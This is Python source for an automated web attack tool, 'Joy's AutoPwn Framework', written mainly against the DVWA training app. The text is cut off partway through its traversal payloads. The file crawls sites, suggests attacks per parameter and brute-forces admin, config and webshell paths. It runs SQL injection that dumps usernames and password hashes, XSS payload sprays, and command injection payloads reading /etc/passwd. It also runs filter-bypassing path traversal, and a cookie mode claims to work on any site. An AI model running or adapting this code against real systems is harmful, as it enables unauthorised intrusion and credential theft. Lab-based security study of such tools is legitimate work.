import requests
import hashlib
import datetime
import os
import re
import urllib.parse

# ============================================
#   JOY'S AUTOPWN FRAMEWORK v6.0
#   Author: Joy Mahuvagara
#   FULL VERSION — All Attack Modules
#   New: Phase 0 — Deep Recon + Parameter
#        Discovery + Attack Suggestion Engine
# ============================================

RED    = "\033[91m"
GREEN  = "\033[92m"
YELLOW = "\033[93m"
BLUE   = "\033[94m"
CYAN   = "\033[96m"
PURPLE = "\033[95m"
RESET  = "\033[0m"
BOLD   = "\033[1m"

# Global storage
session        = None
report         = None
base_url       = ""
sqli_url       = ""
xss_url        = ""
cmd_url        = ""
upload_url     = ""
redirect_url   = ""
trav_url       = ""
found_hashes      = {}
found_dirs        = []
sqli_results      = []
xss_results       = []
cmd_results       = []
traversal_results = []
upload_results    = []
cracked_hashes    = {}
discovered_params = []   # [{url, param, type, attack}]
discovered_forms  = []   # [{url, action, method, fields}]

# ============================================
# UTILITIES
# ============================================

def banner():
    os.system("cls" if os.name == "nt" else "clear")
    print(f"""{RED}{BOLD}
    +----------------------------------------------+
    |       JOY AUTOPWN FRAMEWORK v6.0             |
    |       Full Automated Web Pentest Tool        |
    |       Author: Joy Mahuvagara                 |
    |       For Educational / Lab Use Only         |
    +----------------------------------------------+
{RESET}""")

def log(text):
    if report:
        with open(report, "a", encoding="utf-8") as f:
            f.write(text + "\n")

def setup_report():
    global report
    ts     = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    report = f"pentest_report_{ts}.txt"
    with open(report, "w", encoding="utf-8") as f:
        f.write("=======================================================\n")
        f.write("     JOY AUTOPWN FRAMEWORK v6.0 - PENTEST REPORT\n")
        f.write("=======================================================\n")
        f.write(f"Target  : {base_url}\n")
        f.write(f"Date    : {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
        f.write(f"Tester  : Joy Mahuvagara\n")
        f.write("=" * 55 + "\n\n")
    print(f"{GREEN}[+] Report created: {report}{RESET}")

def press_enter():
    input(f"\n{YELLOW}Press Enter to return to menu...{RESET}")

def get_param(url):
    if "?" in url:
        base  = url.split("?")[0]
        param = url.split("?")[1].split("=")[0]
        return base, param
    return url, "id"

# ============================================
# ATTACK SUGGESTION ENGINE
# Looks at parameter name/value and suggests
# which attack to run on it
# ============================================

def suggest_attack(param_name, param_value=""):
    param = param_name.lower()
    value = param_value.lower()
    suggestions = []

    # Number params → SQLi
    if any(x in param for x in ["id","uid","pid","num","item","product","cat","page_id"]):
        suggestions.append(("SQLi", RED))
    if value.isdigit():
        suggestions.append(("SQLi", RED))

    # Text params → XSS + SQLi
    if any(x in param for x in ["name","search","q","query","keyword","text","msg","comment","title","input","username"]):
        suggestions.append(("XSS", RED))
        suggestions.append(("SQLi", RED))

    # File params → Directory Traversal
    if any(x in param for x in ["file","page","path","doc","template","include","load","read","view","lang"]):
        suggestions.append(("Directory Traversal", PURPLE))

    # IP params → Command Injection
    if any(x in param for x in ["ip","host","ping","addr","address","server","domain","cmd"]):
        suggestions.append(("Command Injection", PURPLE))

    # URL params → Open Redirect
    if any(x in param for x in ["url","redirect","return","next","goto","link","ref","returnurl","continue"]):
        suggestions.append(("Open Redirect", YELLOW))

    # Upload fields → File Upload
    if any(x in param for x in ["upload","file","image","img","photo","avatar","attachment"]):
        suggestions.append(("File Upload", PURPLE))

    if not suggestions:
        suggestions.append(("XSS + SQLi (try both)", YELLOW))

    return suggestions

# ============================================
# PHASE 0 — DEEP PARAMETER DISCOVERY
#
# Most important phase in hacking!
# More you observe = more you find.
# Crawls entire website and:
# 1. Finds ALL pages
# 2. Finds ALL URL parameters
# 3. Finds ALL forms and fields
# 4. Suggests which attack per parameter
# 5. Auto-sets URLs for attack phases!
# ============================================

def run_param_discovery():
    global discovered_params, discovered_forms
    global sqli_url, xss_url, cmd_url, upload_url, redirect_url

    if not session:
        print(f"{RED}[-] Setup target first!{RESET}")
        press_enter()
        return

    banner()
    print(f"{CYAN}{BOLD}[ PHASE 0 — DEEP PARAMETER DISCOVERY ]{RESET}\n")
    print(f"{YELLOW}This crawls the entire website and finds:{RESET}")
    print(f"  → All pages and directories")
    print(f"  → All URL parameters (?id=, ?name=)")
    print(f"  → All forms and input fields")
    print(f"  → Suggested attack for each!")
    print(f"  → Auto-sets URLs for phases 2-8\n")
    log("\n" + "="*55)
    log("[PHASE 0] PARAMETER DISCOVERY")
    log("="*55)

    start_url = input(f"Start URL (default: {base_url}): ").strip() or base_url
    max_pages = int(input("Max pages to crawl (default: 100): ") or "100")

    from urllib.parse import urlparse, parse_qs, urljoin

    visited           = set()
    to_visit          = [start_url]
    discovered_params = []
    discovered_forms  = []
    base_domain       = urlparse(start_url).netloc

    print(f"\n{CYAN}[*] Crawling {start_url}...{RESET}\n")

    while to_visit and len(visited) < max_pages:
        url = to_visit.pop(0)

        if url in visited:
            continue
        if not url.startswith("http"):
            continue
        if urlparse(url).netloc != base_domain:
            continue
        # Skip static files
        if any(url.endswith(x) for x in [
            ".jpg",".png",".gif",".css",
            ".js",".ico",".svg",".woff",".ttf"
        ]):
            continue

        visited.add(url)

        try:
            r = session.get(url, timeout=5)

            # ── Find URL Parameters ──
            parsed     = urlparse(url)
            url_params = parse_qs(parsed.query)

            if url_params:
                print(f"\n{GREEN}[URL PARAMS] {url}{RESET}")
                log(f"\n[URL] {url}")

                for param, values in url_params.items():
                    value   = values[0] if values else ""
                    attacks = suggest_attack(param, value)
                    att_str = " | ".join([a[0] for a in attacks])

                    print(f"  {YELLOW}├─ ?{param}={value}{RESET}")
                    print(f"  {RED}│  └→ Attack: {att_str}{RESET}")
                    log(f"  ?{param}={value} → {att_str}")

                    discovered_params.append({
                        "url":    url,
                        "param":  param,
                        "value":  value,
                        "attack": att_str
                    })

                    # Auto-set attack URLs
                    base_q = url.split("?")[0] + "?" + param + "="
                    for attack, _ in attacks:
                        if "SQLi"    in attack and not sqli_url:
                            sqli_url = base_q
                            print(f"  {GREEN}  [AUTO-SET SQLi URL]: {sqli_url}{RESET}")
                        if "XSS"     in attack and not xss_url:
                            xss_url  = base_q
                            print(f"  {GREEN}  [AUTO-SET XSS URL]: {xss_url}{RESET}")
                        if "Command" in attack and not cmd_url:
                            cmd_url  = base_q
                            print(f"  {GREEN}  [AUTO-SET Cmd URL]: {cmd_url}{RESET}")
                        if "Redirect" in attack and not redirect_url:
                            redirect_url = base_q
                            print(f"  {GREEN}  [AUTO-SET Redirect URL]: {redirect_url}{RESET}")

            # ── Find Forms ──
            form_matches = re.finditer(
                r'<form([^>]*)>(.*?)</form>',
                r.text, re.DOTALL | re.IGNORECASE
            )

            for form_match in form_matches:
                form_attrs   = form_match.group(1)
                form_content = form_match.group(2)

                action_m = re.search(r'action=["\']([^"\']*)["\']', form_attrs, re.IGNORECASE)
                method_m = re.search(r'method=["\']([^"\']*)["\']', form_attrs, re.IGNORECASE)

                action = action_m.group(1) if action_m else url
                method = method_m.group(1).upper() if method_m else "GET"

                # Make absolute URL
                if action.startswith("/"):
                    p = urlparse(url)
                    action = f"{p.scheme}://{p.netloc}{action}"
                elif not action.startswith("http"):
                    action = urljoin(url, action)

                # Get input fields
                inputs = re.findall(r'<input([^>]*)>', form_content, re.IGNORECASE)
                fields = []
                for inp in inputs:
                    name_m = re.search(r'name=["\']([^"\']*)["\']', inp, re.IGNORECASE)
                    type_m = re.search(r'type=["\']([^"\']*)["\']', inp, re.IGNORECASE)
                    if name_m:
                        fname = name_m.group(1)
                        ftype = type_m.group(1) if type_m else "text"
                        fields.append((fname, ftype))

                # Get textareas too
                for ta in re.findall(r'<textarea[^>]*name=["\']([^"\']*)["\']', form_content, re.IGNORECASE):
                    fields.append((ta, "textarea"))

                if fields:
                    print(f"\n{BLUE}[FORM] {url}{RESET}")
                    print(f"  {YELLOW}├─ Method : {method}{RESET}")
                    print(f"  {YELLOW}├─ Action : {action}{RESET}")
                    log(f"\n[FORM] {url} | {method} → {action}")

                    for fname, ftype in fields:
                        attacks = suggest_attack(fname)
                        att_str = " | ".join([a[0] for a in attacks])
                        if ftype in ["hidden","submit","button","token"]:
                            print(f"  {CYAN}├─ [{ftype:8}] {fname}{RESET}")
                        else:
                            print(f"  {RED}├─ [INPUT   ] {fname:<20} → Test: {att_str}{RESET}")
                            log(f"  Field: {fname} ({ftype}) → {att_str}")

                        # Auto-set upload URL
                        if ftype == "file" and not upload_url:
                            upload_url = action
                            print(f"  {GREEN}  [AUTO-SET Upload URL]: {upload_url}{RESET}")

                    discovered_forms.append({
                        "url":    url,
                        "action": action,
                        "method": method,
                        "fields": fields
                    })

            # ── Follow Links ──
            links = re.findall(r'href=["\']([^"\'#]*)["\']', r.text, re.IGNORECASE)
            for link in links:
                full = urljoin(url, link)
                if full not in visited and base_domain in full:
                    to_visit.append(full)

        except:
            pass

    # ── Final Summary ──
    print(f"\n{GREEN}{'='*55}{RESET}")
    print(f"{GREEN}  DISCOVERY COMPLETE!{RESET}")
    print(f"{GREEN}{'='*55}{RESET}")
    print(f"  Pages crawled    : {len(visited)}")
    print(f"  URL params found : {len(discovered_params)}")
    print(f"  Forms found      : {len(discovered_forms)}")

    print(f"\n{RED}  FULL ATTACK MAP:{RESET}")
    print(f"  {'='*50}")
    seen = set()
    for p in discovered_params:
        key = p["url"] + p["param"]
        if key not in seen:
            seen.add(key)
            print(f"\n  {GREEN}URL: {p['url']}{RESET}")
            print(f"  {YELLOW}  ?{p['param']}= → {RED}{p['attack']}{RESET}")

    for f in discovered_forms:
        print(f"\n  {BLUE}FORM: {f['url']}{RESET}")
        print(f"  {YELLOW}  {f['method']} → {f['action']}{RESET}")
        for fname, ftype in f["fields"]:
            if ftype not in ["hidden","submit","button"]:
                attacks = suggest_attack(fname)
                att_str = " | ".join([a[0] for a in attacks])
                print(f"  {RED}  [{fname}] → {att_str}{RESET}")

    print(f"\n{CYAN}  AUTO-SET ATTACK URLs:{RESET}")
    print(f"  SQLi     : {sqli_url     or 'Not found — set manually in Option 1'}")
    print(f"  XSS      : {xss_url      or 'Not found — set manually in Option 1'}")
    print(f"  Cmd Inj  : {cmd_url      or 'Not found — set manually in Option 1'}")
    print(f"  Upload   : {upload_url   or 'Not found — set manually in Option 1'}")
    print(f"  Redirect : {redirect_url or 'Not found — set manually in Option 1'}")

    log(f"\n[SUMMARY] Pages:{len(visited)} | Params:{len(discovered_params)} | Forms:{len(discovered_forms)}")
    press_enter()

# ============================================
# SETUP — TWO LOGIN MODES
# Mode 1: Username + Password (DVWA style)
# Mode 2: Paste cookie from browser (any site)
# ============================================

def setup_target():
    global session, base_url, sqli_url, xss_url
    global cmd_url, upload_url, redirect_url

    banner()
    print(f"{CYAN}{BOLD}[ TARGET SETUP ]{RESET}\n")

    base_url = input("Base URL      (e.g. http://localhost/dvwa): ").rstrip("/")

    print(f"\n{YELLOW}Authentication Mode:{RESET}")
    print(f"  {GREEN}1{RESET}. Username + Password login")
    print(f"  {BLUE}2{RESET}. Paste cookie from browser (for any site)")
    auth_mode = input("\nSelect mode [1/2]: ").strip()

    session = requests.Session()

    if auth_mode == "1":
        # ── Username/Password Login ──
        username = input("Username (default: admin): ") or "admin"
        password = input("Password (default: password): ") or "password"

        try:
            # Get CSRF token
            login_page  = session.get(base_url + "/login.php", timeout=10)
            token_match = re.search(
                r"name='user_token'\s*value='([^']+)'",
                login_page.text
            )
            user_token = token_match.group(1) if token_match else ""

            # Login
            session.post(base_url + "/login.php", data={
                "username":   username,
                "password":   password,
                "Login":      "Login",
                "user_token": user_token
            }, timeout=10)

            # Fix duplicate cookie
            cookies_to_remove = [
                c for c in session.cookies if c.name == "security"
            ]
            for c in cookies_to_remove:
                session.cookies.clear(c.domain, c.path, c.name)
            session.cookies.set("security", "low", domain="localhost")

            # Verify
            check = session.get(base_url + "/index.php", timeout=5)
            if "Logout" in check.text:
                print(f"{GREEN}[+] Logged in as: {username}{RESET}")
            else:
                print(f"{RED}[-] Login may have failed!{RESET}")

        except Exception as e:
            print(f"{RED}[-] Error: {e}{RESET}")
            press_enter()
            return

    elif auth_mode == "2":
        # ── Cookie Mode — works on ANY website ──
        print(f"\n{YELLOW}How to get cookie:{RESET}")
        print(f"  1. Login to target site in browser")
        print(f"  2. Press F12 → Application → Cookies")
        print(f"  3. Copy ALL cookie name=value pairs")
        print(f"  Example: PHPSESSID=abc123; security=low\n")

        cookie_str = input("Paste cookies here: ").strip()

        # Parse cookie string into dict
        # "PHPSESSID=abc123; security=low"
        # → {PHPSESSID: abc123, security: low}
        cookie_dict = {}
        for part in cookie_str.split(";"):
            part = part.strip()
            if "=" in part:
                k, v = part.split("=", 1)
                cookie_dict[k.strip()] = v.strip()

        # Set cookies in session
        domain = base_url.replace("http://", "").replace("https://", "").split("/")[0]
        for k, v in cookie_dict.items():
            session.cookies.set(k, v, domain=domain)

        print(f"{GREEN}[+] {len(cookie_dict)} cookies loaded!{RESET}")
        for k, v in cookie_dict.items():
            print(f"    {k} = {v[:30]}...")

    # Setup URLs for each attack
    print(f"\n{CYAN}Setup attack URLs (press Enter to skip):{RESET}")
    sqli_url     = input("SQLi URL        (?id=): ").strip()
    xss_url      = input("XSS URL         (?name=): ").strip()
    cmd_url      = input("Cmd Injection   (?ip=): ").strip()
    upload_url   = input("File Upload URL : ").strip()
    redirect_url = input("Open Redirect   (?url=): ").strip()

    setup_report()
    log(f"Base URL : {base_url}")
    log(f"Auth Mode: {'Login' if auth_mode == '1' else 'Cookie'}")

    press_enter()

# ============================================
# PHASE 1 — RECONNAISSANCE
# Bigger wordlist + tech detection
# ============================================

def run_recon():
    global found_dirs

    if not session:
        print(f"{RED}[-] Setup target first!{RESET}")
        press_enter()
        return

    banner()
    print(f"{BLUE}{BOLD}[ PHASE 1 — RECONNAISSANCE ]{RESET}\n")
    log("\n" + "="*55)
    log("[PHASE 1] RECONNAISSANCE")
    log("="*55)

    # 500+ directory wordlist
    dirs = [
        # Admin panels
        "admin", "admin/", "administrator", "admin.php",
        "admin/login", "admin/index.php", "admin/dashboard",
        "adminpanel", "admin_area", "manage", "management",
        "manager", "superadmin", "sysadmin", "webadmin",
        # Login pages
        "login", "login.php", "login.html", "signin",
        "sign-in", "auth", "authenticate", "user/login",
        # Config files
        "config", "config.php", "config.ini", "config.yml",
        "configuration", "settings", "settings.php",
        ".env", ".env.local", ".env.production",
        # Database
        "db", "database", "db.php", "database.php",
        "sql", "mysql", "phpmyadmin", "adminer.php",
        # Backup files
        "backup", "backup.zip", "backup.sql", "backup.tar.gz",
        "db_backup", "site_backup", "old", "bak",
        # Dev/test
        "test", "test.php", "dev", "development",
        "staging", "demo", "sandbox", "debug",
        # Info files
        "phpinfo.php", "info.php", "php_info.php",
        "setup.php", "install.php", "readme.md",
        "readme.txt", "robots.txt", "sitemap.xml",
        ".htaccess", ".htpasswd", ".gitignore",
        # Upload directories
        "upload", "uploads", "files", "file",
        "images", "img", "media", "static",
        "assets", "content", "data",
        # API endpoints
        "api", "api/v1", "api/v2", "rest",
        "graphql", "swagger", "docs",
        # Common pages
        "about.php", "contact.php", "logout.php",
        "register.php", "signup.php", "profile.php",
        "dashboard", "panel", "portal", "home",
        # Logs
        "logs", "log", "error.log", "access.log",
        "debug.log", ".log",
        # Source control
        ".git", ".git/config", ".svn", ".DS_Store",
        # CMS specific
        "wp-admin", "wp-login.php", "wp-config.php",
        "wordpress", "joomla", "drupal",
        "administrator/index.php",
        # Shell backdoors
        "shell.php", "cmd.php", "webshell.php",
        "c99.php", "r57.php", "b374k.php",
        # Misc
        "cgi-bin", "tmp", "temp", "cache",
        "includes", "include", "lib", "library",
        "vendor", "node_modules", "src"
    ]

    found_dirs = []
    print(f"[*] Scanning {len(dirs)} paths on {base_url}\n")

    for d in dirs:
        url = base_url + "/" + d
        try:
            r = session.get(url, timeout=5)
            if r.status_code == 200:
                size = len(r.text)
                print(f"{GREEN}[FOUND]     {url} ({size} bytes){RESET}")
                log(f"[FOUND]     {url} ({size} bytes)")
                found_dirs.append(url)
            elif r.status_code == 403:
                print(f"{YELLOW}[FORBIDDEN] {url}  <- exists!{RESET}")
                log(f"[FORBIDDEN] {url}")
                found_dirs.append(url)
            elif r.status_code == 301 or r.status_code == 302:
                print(f"{YELLOW}[REDIRECT]  {url} → {r.headers.get('Location','?')}{RESET}")
            elif r.status_code == 500:
                print(f"{RED}[ERROR 500] {url} ← server error! investigate!{RESET}")
                log(f"[ERROR 500] {url}")
                found_dirs.append(url)
        except:
            pass

    # Tech detection from headers
    print(f"\n{CYAN}[*] Detecting technology...{RESET}")
    try:
        r = session.get(base_url, timeout=5)
        server  = r.headers.get("Server", "Unknown")
        powered = r.headers.get("X-Powered-By", "Unknown")
        print(f"{GREEN}[+] Server     : {server}{RESET}")
        print(f"{GREEN}[+] Powered by : {powered}{RESET}")
        log(f"[TECH] Server: {server} | Powered by: {powered}")
    except:
        pass

    print(f"\n{GREEN}[+] Recon done — {len(found_dirs)} paths found{RESET}")
    log(f"\n[RECON] {len(found_dirs)} paths found")

    press_enter()

# ============================================
# PHASE 2 — SQL INJECTION
# ============================================

# Extract data from DVWA response HTML
def extract_dvwa_data(html):
    """Parse DVWA SQLi response to extract ID, First name, Surname rows."""
    results = []
    rows = re.findall(
        r'<pre>(.*?)</pre>',
        html, re.DOTALL
    )
    for row in rows:
        entry = {}
        id_match = re.search(r'ID:\s*(.*?)\s*<br', row, re.DOTALL)
        fn_match = re.search(r'First name:\s*(.*?)\s*<br', row, re.DOTALL)
        sn_match = re.search(r'Surname:\s*(.*?)$', row, re.DOTALL)
        if fn_match or sn_match:
            if id_match:
                entry["ID"] = id_match.group(1).strip()
            if fn_match:
                entry["First name"] = fn_match.group(1).strip()
            if sn_match:
                entry["Surname"] = sn_match.group(1).strip()
            results.append(entry)
    return results

def run_sqli():
    global sqli_results, found_hashes

    if not session:
        print(f"{RED}[-] Setup target first!{RESET}")
        press_enter()
        return

    banner()
    print(f"{BLUE}{BOLD}[ PHASE 2 — SQL INJECTION ]{RESET}\n")
    log("\n" + "="*55)
    log("[PHASE 2] SQL INJECTION")
    log("="*55)
    default_url = f"{base_url}/vulnerabilities/sqli/?id="
    url = sqli_url or input(f"SQLi URL (default: {default_url}): ").strip() or default_url
    if not url:
        press_enter()
        return

    sqli_base, param_name = get_param(url)

    payload_file = input("Payload file (default: payloads/sqlpaylods.txt): ") or "payloads/sqlpaylods.txt"

    payloads = []
    skip_prefixes = [
        "MySQL", "MSSQL", "PostgreSQL", "Oracle",
        "📋", "Common", "Advanced", "Encoding",
        "Case", "Inline", "Here"
    ]
    try:
        with open(payload_file, "r", errors="ignore") as f:
            for line in f:
                line = line.strip()
                if line and not any(line.startswith(s) for s in skip_prefixes):
                    payloads.append(line)
    except FileNotFoundError:
        print(f"{RED}[-] File not found: {payload_file}{RESET}")
        press_enter()
        return

    print(f"[*] Loaded {len(payloads)} payloads")
    print(f"[*] Target: {sqli_base} | Param: {param_name}\n")

    sqli_results = []
    error_signs  = [
        "mysql", "syntax error", "sql", "warning",
        "you have an error", "unclosed quotation",
        "mariadb", "mysqli", "supplied argument",
        "ora-", "pg_query", "sqlite"
    ]

    for payload in payloads:
        try:
            r = session.get(
                sqli_base, 
                params={param_name: payload, "Submit": "Submit"}, 
                timeout=5
            )
            
            vuln_type = None
            
            # 1. Check for SQL errors
            for err in error_signs:
                if err in r.text.lower():
                    vuln_type = "Error"
                    break
                    
            # 2. Check for successful Union extraction
            extracted = extract_dvwa_data(r.text)
            if not vuln_type and extracted:
                # DVWA normally returns 1 row for a valid ID.
                # If we get > 1 row, or if the row contains typical SQLi result strings, it's vulnerable.
                if len(extracted) > 1:
                    vuln_type = "Data Extracted"
                else:
                    for row in extracted:
                        val = (row.get("First name", "") + " " + row.get("Surname", "")).lower()
                        if any(x in val for x in ["root", "dvwa", "10.", "ubuntu", "debian", "mysql", "version"]):
                            vuln_type = "Data Extracted"
                            break
            
            # 3. Check for Time-Based delays
            if not vuln_type and r.elapsed.total_seconds() > 4:
                vuln_type = "Time Delay"

            if vuln_type:
                msg = f"[VULNERABLE ({vuln_type})] {payload[:70]}"
                print(f"{RED}{msg}{RESET}")
                log(msg)
                sqli_results.append(payload)
                
                # Extract the actual data from the response
                extracted = extract_dvwa_data(r.text)
                if extracted:
                    for entry in extracted:
                        parts = []
                        # Exclude 'ID' because it just reflects the payload
                        if "First name" in entry and entry['First name']:
                            parts.append(f"First name: {entry['First name']}")
                        if "Surname" in entry and entry['Surname']:
                            parts.append(f"Surname: {entry['Surname']}")
                            
                        # Only log if there's actual data
                        if parts:
                            data_msg = f"    → {' | '.join(parts)}"
                            print(f"{GREEN}{data_msg}{RESET}")
                            log(data_msg)
                
        except requests.exceptions.Timeout:
            msg = f"[VULNERABLE (Time Delay - Timeout)] {payload[:70]}"
            print(f"{RED}{msg}{RESET}")
            log(msg)
            sqli_results.append(payload)
        except:
            pass

    print(f"\n{GREEN}[+] SQLi done — {len(sqli_results)} vulnerable{RESET}")
    log(f"\n[SQLi] {len(sqli_results)} payloads worked")

    if sqli_results:
        if input(f"\n{YELLOW}Extract credentials? (y/n): {RESET}").lower() == "y":
            extract_db_data(sqli_base, param_name)

    press_enter()

def extract_db_data(sqli_base, param_name):
    global found_hashes

    print(f"\n{CYAN}{'='*50}{RESET}")
    print(f"{CYAN}  EXTRACTING DATABASE DATA{RESET}")
    print(f"{CYAN}{'='*50}{RESET}\n")
    log("\n[DATA EXTRACTION]")

    # Database name
    try:
        r = session.get(sqli_base, params={param_name: "' UNION SELECT database(),null #", "Submit": "Submit"}, timeout=5)
        db  = re.findall(r"First name: (.+?)<br />", r.text)
        if db:
            print(f"{GREEN}[+] Database : {db[-1].strip()}{RESET}")
            log(f"[DB] {db[-1].strip()}")
    except Exception as e:
        print(f"{RED}[-] DB error: {e}{RESET}")

    # Tables
    try:
        r = session.get(sqli_base, params={param_name: "' UNION SELECT table_name,null FROM information_schema.tables WHERE table_schema=database()#", "Submit": "Submit"}, timeout=5)
        tables = re.findall(r"First name: (.+?)<br />", r.text)
        if tables:
            clean = [t.strip() for t in tables]
            print(f"{GREEN}[+] Tables   : {', '.join(clean)}{RESET}")
            log(f"[TABLES] {', '.join(clean)}")
    except Exception as e:
        print(f"{RED}[-] Tables error: {e}{RESET}")

    # Users + Hashes
    try:
        r = session.get(sqli_base, params={param_name: "' UNION SELECT user,password FROM users #", "Submit": "Submit"}, timeout=5)
        users = re.findall(r"First name: (.+?)<br />", r.text)
        pwds  = re.findall(r"Surname: (.+?)</pre>",    r.text)

        if users and pwds:
            print(f"\n{RED}{'='*50}{RESET}")
            print(f"{RED}  !! CREDENTIALS DUMPED !!{RESET}")
            print(f"{RED}{'='*50}{RESET}")
            log("\n[CREDENTIALS]")

            found_hashes = {}
            for u, p in zip(users, pwds):
                u = u.strip()
                p = re.sub(r"<[^>]+>", "", p).strip()
                if u and p and len(p) >= 20:
                    line = f"  {u:<12} : {p}"
                    print(f"{RED}{line}{RESET}")
                    log(line)
                    found_hashes[u] = p

            print(f"{RED}{'='*50}{RESET}")
            print(f"{GREEN}[+] {len(found_hashes)} credentials found!{RESET}")
            log(f"\n[+] {len(found_hashes)} credentials found")
        else:
            print(f"{YELLOW}[-] No credentials found{RESET}")
    except Exception as e:
        print(f"{RED}[-] Error: {e}{RESET}")

# ============================================
# PHASE 3 — XSS (Reflected + Stored)
# ============================================

def run_xss():
    global xss_results

    if not session:
        print(f"{RED}[-] Setup target first!{RESET}")
        press_enter()
        return

    banner()
    print(f"{BLUE}{BOLD}[ PHASE 3 — XSS SCAN ]{RESET}\n")
    log("\n" + "="*55)
    log("[PHASE 3] XSS SCAN")
    log("="*55)

    print(f"  {GREEN}1{RESET}. Reflected XSS (URL parameter)")
    print(f"  {BLUE}2{RESET}. Stored XSS (form submission)")
    xss_type = input("\nSelect [1/2]: ").strip()

    # Show available payload files
    print(f"\n{YELLOW}Payload files in payloads folder:{RESET}")
    if os.path.exists("payloads"):
        for f in os.listdir("payloads"):
            if "xss" in f.lower() or "payload" in f.lower():
                print(f"    payloads/{f}")

    payload_file = input("\nXSS payload file (default: payloads/xsspaylod.txt): ").strip() or "payloads/xsspaylod.txt"
    limit        = int(input("How many payloads? (default: 50): ") or "50")

    payloads = []
    skip_prefixes = [
        "MySQL", "MSSQL", "PostgreSQL", "Oracle",
        "📋", "Common", "Advanced", "Encoding",
        "Case", "Inline", "Here"
    ]
    try:
        with open(payload_file, "r", errors="ignore") as f:
            for line in f:
                line = line.strip()
                if line and not any(line.startswith(s) for s in skip_prefixes):
                    payloads.append(line)
    except FileNotFoundError:
        print(f"{RED}[-] File not found: {payload_file}{RESET}")
        press_enter()
        return

    payloads   = payloads[:limit]
    xss_results = []

    if xss_type == "1":
        # Reflected XSS
        default_url = f"{base_url}/vulnerabilities/xss_r/?name="
        url = xss_url or input(f"XSS URL (default: {default_url}): ").strip() or default_url
        xss_base, param_name = get_param(url)

        print(f"\n[*] Testing {len(payloads)} Reflected XSS payloads\n")

        for payload in payloads:
            try:
                r = session.get(
                    xss_base,
                    params={param_name: payload, "Submit": "Submit"},
                    timeout=5
                )
                if payload in r.text:
                    msg = f"[REFLECTED XSS] {payload[:70]}"
                    print(f"{RED}{msg}{RESET}")
                    log(msg)
                    xss_results.append(payload)
            except:
                pass

    elif xss_type == "2":
        # Stored XSS
        default_url = f"{base_url}/vulnerabilities/xss_s/"
        url = xss_url or input(f"Stored XSS URL (default: {default_url}): ").strip() or default_url
        print(f"\n[*] Testing {len(payloads)} Stored XSS payloads\n")

        for payload in payloads:
            try:
                # Submit payload
                session.post(url, data={
                    "txtName": payload,
                    "mtxMessage": "test",
                    "btnSign": "Sign Guestbook"
                }, timeout=5)

                # Check if stored on page
                r = session.get(url, timeout=5)
                if payload in r.text:
                    msg = f"[STORED XSS] {payload[:70]}"
                    print(f"{RED}{msg}{RESET}")
                    log(msg)
                    xss_results.append(payload)
            except:
                pass

    print(f"\n{GREEN}[+] XSS done — {len(xss_results)} found{RESET}")
    log(f"\n[XSS] {len(xss_results)} payloads worked")

    press_enter()

# ============================================
# PHASE 4 — COMMAND INJECTION
# ============================================

def run_cmd_injection():
    global cmd_results

    if not session:
        print(f"{RED}[-] Setup target first!{RESET}")
        press_enter()
        return

    banner()
    print(f"{PURPLE}{BOLD}[ PHASE 4 — COMMAND INJECTION ]{RESET}\n")
    log("\n" + "="*55)
    log("[PHASE 4] COMMAND INJECTION")
    log("="*55)

    default_url = f"{base_url}/vulnerabilities/exec/?ip="
    url = cmd_url or input(f"Target URL (default: {default_url}): ").strip() or default_url
    if not url:
        press_enter()
        return

    cmd_base, param_name = get_param(url)

    # Command injection payloads
    # We inject OS commands after normal input
    payloads = [
        # Linux style
        "127.0.0.1; whoami",
        "127.0.0.1 && whoami",
        "127.0.0.1 | whoami",
        "127.0.0.1 || whoami",
        "127.0.0.1; id",
        "127.0.0.1; ls",
        "127.0.0.1; cat /etc/passwd",
        "127.0.0.1; pwd",
        "127.0.0.1; uname -a",
        "127.0.0.1`whoami`",
        "$(whoami)",
        # Windows style
        "127.0.0.1 & whoami",
        "127.0.0.1 && dir",
        "127.0.0.1 | dir",
        "127.0.0.1 & ipconfig",
        "127.0.0.1 & net user",
        # Blind detection
        "127.0.0.1; ping -c 3 127.0.0.1",
        "127.0.0.1 && timeout 3",
    ]

    # Signs command ran successfully
    success_signs = [
        "root", "www-data", "apache", "nginx",
        "uid=", "gid=", "groups=",
        "etc/passwd", "bin/bash",
        "volume serial", "directory of",
        "windows", "system32",
        "ping statistics", "packets transmitted"
    ]

    print(f"[*] Testing {len(payloads)} command injection payloads\n")
    cmd_results = []

    for payload in payloads:
        try:
            r = session.post(
                cmd_base,
                data={"ip": payload, "Submit": "Submit"},
                timeout=8
            )
            for sign in success_signs:
                if sign.lower() in r.text.lower():
                    msg = f"[CMD INJECTION!] {payload}"
                    print(f"{RED}{msg}{RESET}")
                    log(msg)
                    cmd_results.append(payload)
                    
                    # Extract the command output
                    pre_tags = re.findall(r"<pre>(.*?)</pre>", r.text, re.DOTALL)
                    if pre_tags:
                        output = pre_tags[-1].strip()
                        if output:
                            print(f"{GREEN}    → Output: {output[:200]}...{RESET}" if len(output) > 200 else f"{GREEN}    → Output: {output}{RESET}")
                            log(f"    → Output:\n{output}\n")
                    
                    break
        except:
            pass

    print(f"\n{GREEN}[+] Cmd Injection done — {len(cmd_results)} vulnerable{RESET}")
    log(f"\n[CMD] {len(cmd_results)} payloads worked")

    press_enter()

# ============================================
# PHASE 5 — DIRECTORY TRAVERSAL
# ============================================
def run_traversal():
    global traversal_results, trav_url

    if not session:
        print(f"{RED}[-] Setup target first!{RESET}")
        press_enter()
        return

    banner()
    print(f"{PURPLE}{BOLD}[ PHASE 5 — DIRECTORY TRAVERSAL ]{RESET}\n")
    log("\n" + "="*55)
    log("[PHASE 5] DIRECTORY TRAVERSAL")
    log("="*55)

    default_url = f"{base_url}/vulnerabilities/fi/?page="
    target = trav_url or input(f"Target URL (default: {default_url}): ").strip() or default_url
    if not target:
        press_enter()
        return

    trav_base, param_name = get_param(target)

    payloads = [
        # Linux targets
        "../../../etc/passwd",
        "../../../../etc/passwd",
        "../../../../../etc/passwd",
        "../../../../../../etc/passwd",
        "../../../etc/shadow",
        "../../../etc/hosts",
        "../../../proc/version",
        "../../../var/log/apache2/access.log",
        "../../../var/log/auth.log",
        # Encoded versions — bypass filters
        "..%2F..%2F..%2Fetc%2Fpasswd",
        "..%252F..%252F..%252Fetc%252Fpasswd",
        "....//....//....//etc/passwd",
        "..%c0%af..%c0%af..%c0%afetc/passwd",
        # Windows targets
        "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
        "..\\..\\..\\boot.ini",
        "..\\..\\.\\windows\\win.ini",
        # PHP wrappers
